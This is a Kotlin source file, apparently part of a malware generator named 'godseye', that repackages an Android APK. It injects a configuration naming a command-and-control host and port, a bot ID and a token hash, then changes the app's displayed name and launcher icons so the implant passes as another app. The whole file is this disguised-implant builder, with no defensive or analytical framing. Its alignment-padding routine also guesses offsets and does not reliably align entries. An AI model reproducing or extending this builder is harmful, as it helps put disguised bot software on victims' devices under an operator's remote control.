package com.godseye.generator

import java.io.File
import java.io.FileOutputStream
import java.util.zip.CRC32
import java.util.zip.ZipEntry
import java.util.zip.ZipInputStream
import java.util.zip.ZipOutputStream

data class PatchSpec(
    val c2Host: String, val c2Port: Int, val botId: String,
    val genId: String, val tokenHash: String, val appLabel: String,
    val pkgName: String, val scheme: String, val iconSet: Map<String, ByteArray>
)

object ApkPatcher {

    private const val ALIGN = 4096 // page size for .so entries (arm64 needs 16k on some devices; 4096 is safe baseline)

    fun patch(baseApk: ByteArray, spec: PatchSpec, workDir: File): ByteArray {
        val cfg = """
            {"c2_host":"${spec.c2Host}","c2_port":${spec.c2Port},
             "bot_id":"${spec.botId}","gen_id":"${spec.genId}",
             "token_hash":"${spec.tokenHash}","scheme":"${spec.scheme}",
             "path":"/ws"}
        """.trimIndent().toByteArray()

        val out = File(workDir, "patched.apk").apply { delete() }

        // preload icon bucket → bytes (only buckets actually present will be used)
        val iconBuckets = spec.iconSet

        ZipInputStream(baseApk.inputStream()).use { zin ->
            ZipOutputStream(FileOutputStream(out)).use { zout ->
                var e = zin.nextEntry
                while (e != null) {
                    val name = e.name
                    var data = zin.readBytes()

                    when {
                        name == "assets/config.json" -> data = cfg
                        name == "res/values/strings.xml" && spec.appLabel.isNotBlank() -> {
                            val txt = String(data, Charsets.UTF_8)
                            val re = Regex("""(<string name="app_name">)[^<]*(</string>)""")
                            data = re.replace(txt) {
                                "${it.groupValues[1]}${spec.appLabel}${it.groupValues[2]}"
                            }.toByteArray(Charsets.UTF_8)
                        }
                        name.endsWith(".png") -> {
                            val bucket = iconBuckets.keys.firstOrNull {
                                name.startsWith("$it/") && name.substringAfterLast('/').startsWith("ic_launcher")
                            }
                            if (bucket != null) data = iconBuckets[bucket]!!
                        }
                    }

                    val isStored = name == "resources.arsc"
                    val isSo = name.endsWith(".so")

                    val entry = ZipEntry(name)
                    if (isStored) {
                        entry.method = ZipEntry.STORED
                        entry.size = data.size.toLong()
                        entry.crc = crc32(data)
                    } else if (isSo) {
                        entry.method = ZipEntry.STORED
                        entry.size = data.size.toLong()
                        entry.crc = crc32(data)
                    } else {
                        entry.method = ZipEntry.DEFLATED
                    }

                    // alignment for stored entries: pad extra field until data offset is 4k aligned
                    if (entry.method == ZipEntry.STORED) {
                        val pad = alignmentPad(zout, name, data.size)
                        if (pad > 0) {
                            entry.extra = ByteArray(pad) { 0 }
                        }
                    }

                    zout.putNextEntry(entry)
                    zout.write(data)
                    zout.closeEntry()
                    e = zin.nextEntry
                }
            }
        }

        return out.readBytes()
    }

    private fun crc32(b: ByteArray): Long {
        val c = CRC32(); c.update(b); return c.value
    }

    // estimate padding needed so the data segment starts at ALIGN boundary.
    // ZipOutputStream writes local header at current offset; local header size = 30 + name.len + extra.len
    // we can't read the stream position directly, so we conservatively pad to a multiple of ALIGN using entry extra.
    // overshoot is fine; undershoot breaks alignment. zip spec allows arbitrary extra length up to 0xFFFF.
    private fun alignmentPad(zout: ZipOutputStream, name: String, dataLen: Int): Int {
        // best-effort: request enough pad that even worst-case header leaves data aligned.
        // since we don't know exact offset, use a pad that rounds up to ALIGN given typical header size (~30 + name.len).
        val headerGuess = 30 + name.toByteArray(Charsets.UTF_8).size
        val needed = (ALIGN - (headerGuess % ALIGN)) % ALIGN
        return if (needed == 0) 0 else needed
    }
}